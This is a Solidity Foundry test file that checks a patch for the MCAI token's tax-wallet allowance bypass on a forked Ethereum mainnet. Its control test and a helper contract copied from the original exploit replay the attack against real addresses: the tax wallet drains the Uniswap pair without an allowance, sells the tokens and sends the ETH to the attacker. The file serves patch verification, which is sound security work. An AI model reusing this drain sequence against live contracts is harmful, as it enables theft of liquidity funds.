// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the MCAI (Jan 2025) tax-wallet allowance bypass.
//
// The fix (patch/fix.diff): MCAI's private `_decreaseAllowance` returns `amount` for every
// caller instead of 0 for `msg.sender == _taxWallet` (and for the `_deadWallet` branch), so
// `transferFrom` always charges the moved amount against `_allowances[sender][msg.sender]`.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground runs
// in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-01-MCAI_exp --match-path test/MCAI_patch.sol -vv

interface IMCAI {
    function balanceOf(address who) external view returns (uint256);
    function allowance(address owner, address spender) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
}

interface IPairV2 {
    function sync() external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IRouterV2 {
    function swapExactETHForTokensSupportingFeeOnTransferTokens(
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external payable;

    function swapExactTokensForETHSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

address constant P_ATTACKER = 0x0C8ecf2BbF9361fa2DD0Bd29ea473FB790aB7fEE;
address constant P_TAX_WALLET = 0xdDF062714911A2e59996Eb94A57b7040Ea44309D; // MCAI `_taxWallet` at the fork block
IMCAI constant P_MCAI = IMCAI(0x810B5902CB2ac2Fa63dFE4A6935EA32aED975cc8);
address constant P_WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant P_PAIR = 0x660a6619574e87d12Ba7Fa3F5679D5D7F587A4fE;
IRouterV2 constant P_ROUTER = IRouterV2(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);

/// The helper from test/MCAI_exp.sol (sync, sell the drained MCAI, forward the ETH),
/// copied so it can run against both versions.
contract MCAIPatchHelper {
    function attack() external {
        require(msg.sender == P_ATTACKER, "only attacker");
        IPairV2(P_PAIR).sync();
        P_MCAI.approve(address(P_ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(P_MCAI);
        path[1] = P_WETH;
        P_ROUTER.swapExactTokensForETHSupportingFeeOnTransferTokens(
            P_MCAI.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
        (bool sent,) = payable(P_ATTACKER).call{value: address(this).balance}("");
        require(sent, "ETH forwarding failed");
    }

    receive() external payable {}
}

contract MCAIPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x810b5902cb2ac2fa63dfe4a6935ea32aed975cc8.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 21_720_380);
        vm.label(P_ATTACKER, "Attacker EOA");
        vm.label(P_TAX_WALLET, "MCAI tax wallet");
        vm.label(address(P_MCAI), "MCAI");
        vm.label(P_WETH, "WETH");
        vm.label(P_PAIR, "MCAI/WETH pair");
        vm.label(address(P_ROUTER), "Uniswap V2 router");
    }

    function _applyPatch() internal {
        vm.etch(address(P_MCAI), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// anvil_state.json already has an account at this test's first CREATE address
    /// (0x5615…b72f, the helper of the original run), so deploy the helper with CREATE2.
    function _newHelper() internal returns (MCAIPatchHelper) {
        return new MCAIPatchHelper{salt: keccak256("MCAI_patch")}();
    }

    function _drainAmount() internal view returns (uint256) {
        uint256 pairMcai = P_MCAI.balanceOf(P_PAIR);
        return pairMcai - pairMcai / 10_000;
    }

    /// Control: on the original code the tax wallet drains the pair with zero allowance.
    function test_vulnerable_taxWalletDrainsPair() public {
        uint256 attackerBefore = P_ATTACKER.balance;
        uint256 pairWethBefore = IMCAI(P_WETH).balanceOf(P_PAIR);
        MCAIPatchHelper helper = _newHelper();
        uint256 drain = _drainAmount();
        assertEq(P_MCAI.allowance(P_PAIR, P_TAX_WALLET), 0, "pair did not approve tax wallet");

        vm.prank(P_TAX_WALLET, P_ATTACKER);
        P_MCAI.transferFrom(P_PAIR, address(helper), drain);
        vm.prank(P_ATTACKER, P_ATTACKER);
        helper.attack();

        uint256 profit = P_ATTACKER.balance - attackerBefore;
        emit log_named_decimal_uint("vulnerable: attacker ETH profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair WETH before", pairWethBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WETH after", IMCAI(P_WETH).balanceOf(P_PAIR), 18);
        assertGt(profit, 11 ether, "vulnerable MCAI lets the tax wallet drain the pair");
    }

    /// Same attack against the patched token: the zero-allowance transferFrom reverts and the
    /// pair keeps both its MCAI and its WETH.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 attackerBefore = P_ATTACKER.balance;
        uint256 pairMcaiBefore = P_MCAI.balanceOf(P_PAIR);
        uint256 pairWethBefore = IMCAI(P_WETH).balanceOf(P_PAIR);
        MCAIPatchHelper helper = _newHelper();
        uint256 drain = _drainAmount();
        assertEq(P_MCAI.allowance(P_PAIR, P_TAX_WALLET), 0, "pair did not approve tax wallet");

        vm.prank(P_TAX_WALLET, P_ATTACKER);
        vm.expectRevert(bytes("ERC20: transfer amount exceeds allowance"));
        P_MCAI.transferFrom(P_PAIR, address(helper), drain);

        // The helper has nothing to sell: its run swaps 0 MCAI, which the pair rejects.
        vm.prank(P_ATTACKER, P_ATTACKER);
        vm.expectRevert();
        helper.attack();

        emit log_named_decimal_uint("patched: pair MCAI after (9 dp)", P_MCAI.balanceOf(P_PAIR), 9);
        emit log_named_decimal_uint("patched: pair WETH after", IMCAI(P_WETH).balanceOf(P_PAIR), 18);
        assertEq(P_MCAI.balanceOf(P_PAIR), pairMcaiBefore, "pair keeps its MCAI");
        assertEq(IMCAI(P_WETH).balanceOf(P_PAIR), pairWethBefore, "pair keeps its WETH");
        assertEq(P_MCAI.balanceOf(address(helper)), 0, "helper received nothing");
        assertEq(P_ATTACKER.balance, attackerBefore, "attacker gains nothing");
    }

    /// The tax wallet is now an ordinary spender: it can only move what it was approved for,
    /// and the allowance is consumed.
    function test_patched_taxWalletNeedsAllowance() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.prank(P_PAIR);
        P_MCAI.transfer(alice, 1_000e9);

        vm.prank(P_TAX_WALLET);
        vm.expectRevert(bytes("ERC20: transfer amount exceeds allowance"));
        P_MCAI.transferFrom(alice, P_TAX_WALLET, 1e9);

        vm.prank(alice);
        P_MCAI.approve(P_TAX_WALLET, 400e9);
        vm.prank(P_TAX_WALLET);
        P_MCAI.transferFrom(alice, P_TAX_WALLET, 400e9);
        assertEq(P_MCAI.allowance(alice, P_TAX_WALLET), 0, "allowance consumed");
        assertEq(P_MCAI.balanceOf(alice), 600e9, "alice debited exactly the approved amount");

        // The old `_deadWallet` branch is closed too: a non-pair holder's allowance is charged
        // even when the recipient is 0xdead.
        vm.prank(P_TAX_WALLET);
        vm.expectRevert(bytes("ERC20: transfer amount exceeds allowance"));
        P_MCAI.transferFrom(alice, address(0xdead), 1e9);
    }

    /// Honest trading still works: buy MCAI with ETH through the router, then sell it back,
    /// which only goes through once the router is approved.
    ///
    /// Every sell into the pair runs MCAI's `payable(_taxWallet).transfer(...)`; at the fork block
    /// `_taxWallet` is the attacker's contract, whose fallback only accepts that call when
    /// `tx.origin` is the attacker EOA (identical on both versions, unrelated to the fix). The sell
    /// therefore runs with `tx.origin = P_ATTACKER`; `msg.sender` is still bob.
    function test_patched_buyAndSellThroughRouter() public {
        _applyPatch();
        address bob = makeAddr("bob");
        vm.deal(bob, 1 ether);
        address[] memory buyPath = new address[](2);
        buyPath[0] = P_WETH;
        buyPath[1] = address(P_MCAI);

        vm.prank(bob);
        P_ROUTER.swapExactETHForTokensSupportingFeeOnTransferTokens{value: 0.1 ether}(0, buyPath, bob, block.timestamp);
        uint256 bought = P_MCAI.balanceOf(bob);
        assertGt(bought, 0, "bought MCAI");
        emit log_named_decimal_uint("patched: bob bought MCAI (9 dp)", bought, 9);

        address[] memory sellPath = new address[](2);
        sellPath[0] = address(P_MCAI);
        sellPath[1] = P_WETH;

        // Without an approval the router's transferFrom is refused by the allowance check.
        vm.prank(bob, P_ATTACKER);
        vm.expectRevert(bytes("TransferHelper: TRANSFER_FROM_FAILED"));
        P_ROUTER.swapExactTokensForETHSupportingFeeOnTransferTokens(bought, 0, sellPath, bob, block.timestamp);

        uint256 ethBefore = bob.balance;
        vm.prank(bob);
        P_MCAI.approve(address(P_ROUTER), bought);
        vm.prank(bob, P_ATTACKER);
        P_ROUTER.swapExactTokensForETHSupportingFeeOnTransferTokens(bought, 0, sellPath, bob, block.timestamp);
        emit log_named_decimal_uint("patched: bob ETH back from sell", bob.balance - ethBefore, 18);
        assertEq(P_MCAI.balanceOf(bob), 0, "all MCAI sold");
        assertEq(P_MCAI.allowance(bob, address(P_ROUTER)), 0, "router allowance consumed");
        assertGt(bob.balance, ethBefore, "sell paid out ETH");
    }
}
